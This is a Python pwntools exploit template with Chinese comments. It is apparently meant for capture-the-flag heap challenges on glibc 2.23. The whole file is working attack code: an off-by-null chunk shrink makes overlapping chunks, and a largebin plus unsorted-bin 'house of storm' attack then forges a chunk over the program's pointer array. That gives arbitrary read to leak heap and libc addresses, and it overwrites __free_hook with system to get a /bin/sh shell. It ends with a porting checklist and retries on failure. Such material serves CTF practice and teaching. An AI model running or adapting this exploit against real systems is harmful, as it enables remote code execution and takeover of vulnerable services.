from pwn import *

# ── 通用模板：chunk shrink → 两次重叠 → largebin attack + unsorted attack（house of storm）
# 适用：glibc 2.23 系（fastbin 被 mallopt 关掉，或题目本来没有 fastbin 干扰）、菜单堆、有 off-by-null
# 目标：拿到程序固定地址数组（存 ptr/size 的那块）的改写能力 → 任意读泄 libc → 打 __free_hook
# 移植：改 ARRAY / 菜单提示串 / 各 slot 编号；远程地址和 flag 不写死

context(arch='amd64', os='linux', log_level='info')

HOST  = '1.2.3.4'
PORT  = 9999
ARRAY = 0x13370000 + 0x800      # 数组基址（固定 mmap / bss；PIE 题先 leak 再填）
FREE_HOOK = 0x3c67a8            # libc 2.23
SYSTEM    = 0x45390
LEAK_OFF  = 0x3c4b78            # = __malloc_hook + 0x68


def add(size):
    p.sendlineafter(b'Command: ', b'1')
    p.sendlineafter(b'Size: ', str(size).encode())


def edit(idx, data):
    p.sendlineafter(b'Command: ', b'2')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.sendlineafter(b'Size: ', str(len(data)).encode())
    p.sendafter(b'Content: ', data)


def delete(idx):
    p.sendlineafter(b'Command: ', b'3')
    p.sendlineafter(b'Index: ', str(idx).encode())


def show(idx):
    p.sendlineafter(b'Command: ', b'4')
    p.sendlineafter(b'Index: ', str(idx).encode())


def run():
    global p
    p = remote(HOST, PORT)          # 本地调试改 process('./chall')

    # ===== 1. 铺两组“小-大-小” =====
    add(0x18); add(0x508); add(0x18)          # 0 1 2
    edit(1, b'a' * 0x4f0 + p64(0x500))        # 大块尾部埋假 prev_size = 0x500
    add(0x18); add(0x508); add(0x18)          # 3 4 5
    edit(4, b'a' * 0x4f0 + p64(0x500))
    add(0x18)                                 # 6 占位

    # ===== 2. 第一处 chunk shrink：slot1 ↔ chunk7 重叠 =====
    delete(1)                                 # 大块进 unsorted，清下一块 PREV_INUSE
    edit(0, b'a' * 0xc)                       # off-by-null：0x511 -> 0x500（长度必须是 size-12）
    add(0x18); add(0x4d8)                     # 从 0x500 切 0x20 + 0x4e0（chunk7）
    delete(1); delete(2)                      # 向后合并出 0x530，把 chunk7 包住
    add(0x38); add(0x4e8)                     # 0x40 压住 chunk7 头；0x4f0 = U（后进 unsorted）

    # ===== 3. 第二处 chunk shrink：只切一部分，留 0x4e0 = L 在 unsorted =====
    delete(4)
    edit(3, b'a' * 0xc)
    add(0x18); add(0x4d8)                     # 0x20 + 0x4e0 = chunk8
    delete(4); delete(5)                      # 合并 0x530
    add(0x48)                                 # 切 0x50；剩 0x4e0 = L（关键：和 U 同 bin 不同大小）

    # ===== 4. L 挤进 largebin，U 留在 unsorted =====
    delete(2)
    add(0x4e8)                                # 扫描时 L 放不下 → 进 largebin；U 原样要回
    delete(2)                                 # U 再进 unsorted，等最后触发

    # ===== 5. largebin attack：给假块伪造 size / bk =====
    fake_chunk = ARRAY - 0x20                 # 假 chunk 头；malloc 成功返回 ARRAY-0x10
    edit(7, b'a' * 0x10 + p64(0) + p64(0x4f1) + p64(0) + p64(fake_chunk))
    payload  = b'a' * 0x20 + p64(0) + p64(0x4e1) + p64(0) + p64(fake_chunk + 8)
    payload += p64(0) + p64(fake_chunk - 0x18 - 5)
    edit(8, payload)

    # ===== 6. house of storm：malloc(0x48) 返回假块 =====
    add(0x48)
    # 覆盖数组头：key 清零（裸地址）+ 过 show 权限校验 + slot0 指回数组自己
    edit(2, p64(0) * 5 + p64(0x13377331) + p64(ARRAY))

    # ===== 7. 任意读：泄 heap =====
    payload = p64(0) * 3 + p64(0x13377331) + p64(ARRAY) + p64(0x1000)
    payload += p64(fake_chunk + 3) + p64(8)
    edit(0, payload)                          # 重写数组：slot1 = (fake_chunk+3, 8)
    show(1)
    p.recvuntil(b']: ')
    heap = u64(p.recv(8))                     # largebin attack 写进去的堆地址

    # ===== 8. 泄 libc =====
    payload = p64(0) * 3 + p64(0x13377331) + p64(ARRAY) + p64(0x1000)
    payload += p64(heap + 0x10) + p64(8)
    edit(0, payload)
    show(1)
    p.recvuntil(b']: ')
    libc_base = u64(p.recv(8)) - LEAK_OFF

    # ===== 9. __free_hook = system =====
    free_hook = libc_base + FREE_HOOK
    system    = libc_base + SYSTEM
    payload  = p64(0) * 4 + p64(ARRAY) + p64(0x1000) + p64(free_hook) + p64(8 + 12)
    payload += p64(ARRAY + 0x48) + b'/bin/sh\x00'
    edit(0, payload)                          # slot1 = (free_hook, 20)，"/bin/sh" 放 ARRAY+0x48
    edit(1, p64(system))                      # 写 __free_hook
    delete(2)                                 # free(ARRAY+0x48) → system("/bin/sh")

    p.interactive()


if __name__ == '__main__':
    for attempt in range(30):                 # house of storm 有概率失败（0x55/0x56），必须重试
        try:
            run()
            break
        except EOFError:
            log.warning('attempt %d: 0x55 分支崩了，重试' % attempt)
        except Exception as e:
            log.warning('attempt %d failed: %r' % (attempt, e))

    # ── 移植检查表（缺一条就别套这个模板）────────────────────────
    # 1. off-by-null 能改到“下一块 size 的最低位”（固定多写 1 字节）
    # 2. 程序把 (ptr,size) 放在固定地址数组里，且能改它的 read 长度 / 有 show
    # 3. show 有权限校验（改数组时要补回，如 0x13377331）
    # 4. glibc 2.23 系（2.26+ 有 tcache，chunk shrink 合并流程会变）
    # 5. fastbin 被关（0x20 的块不能进 fastbin，否则不参与合并）
    # 6. 两个空闲块要能同时存在：unsorted 的 U 比 largebin 的 L 大，且同 largebin 索引、大小不同
    # 7. 假块 size 靠错位写堆地址第 6 字节得到（0x56 = 0x50 | IS_MMAPPED | NON_MAIN_ARENA）
    # 8. 地址偏移以题目 libc 为准：先本地 p.libs()/gdb 标定，再改 FREE_HOOK / SYSTEM / LEAK_OFF

    # ── 小抄：中文提示必须 .encode() ──────────────────────────────
    # b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
    # '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
